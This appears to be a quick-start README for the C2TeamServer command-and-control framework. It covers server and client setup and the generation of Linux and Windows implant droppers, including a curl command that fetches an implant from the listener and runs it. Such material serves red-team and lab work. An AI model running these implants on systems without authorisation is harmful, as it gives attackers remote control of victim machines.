# Quick setup

On one terminal launch the TeamServer:

```bash
cd /opt
wget -q $(wget -q -O - 'https://api.github.com/repos/maxDcb/C2TeamServer/releases/latest' | jq -r '.assets[] | select(.name=="Release.tar.gz").browser_download_url') -O ./C2TeamServer.tar.gz && mkdir C2TeamServer && tar xf C2TeamServer.tar.gz -C C2TeamServer --strip-components 1
rm C2TeamServer.tar.gz
cd /opt/C2TeamServer/TeamServer
vi TeamServerConfig.json
# edit DomainName or ExposedIp to reflect where the beacon will connect back to
./TeamServer
```

On another terminal launch the client:

```bash
pipx install git+https://github.com/maxDcb/C2TeamServer.git#subdirectory=C2Client 
export C2_CERT_PATH=/opt/C2TeamServer/TeamServer/server.crt
c2client --ip 127.0.0.0 --port 50051 --dev
```

You are presented with the client, a listener is already launched on 0.0.0.0:8443:

![image](https://github.com/user-attachments/assets/e9f3b02e-9055-4005-a2dc-d29fa0611d64)

# First linux implant

On the "Terminal" tab we will generate a linux dropper, in my example the Listener hash is "oHsu7BjR":

```
Dropper ElfDropper oH oH
```

It is possible that the cloning of the dropper repositories didn't set the rights of some scripts. In this case you will need to "chmod +x" those scripts.

![image](https://github.com/user-attachments/assets/1c8372e2-9d12-4927-b1a4-9b852fc742a8)

Let's launch the presented cmd on our linux machine:

```
curl -k https://10.0.2.15:8443/images/commun/1.084.4584/serv/implant -o ./test
chmod +x ./test
./test
```

![image](https://github.com/user-attachments/assets/f7fa012b-6588-4f91-845d-cd9d6aad359f)

A new sessions is now displayed on the client and ready to be used:

![image](https://github.com/user-attachments/assets/0fd2db4e-455c-437e-a7df-463fccfedc59)

# First windows implant

```
Dropper PowershellWebDelivery oH o
```

![image](https://github.com/user-attachments/assets/6baaacb7-c726-4770-984a-34b7b62dea19)
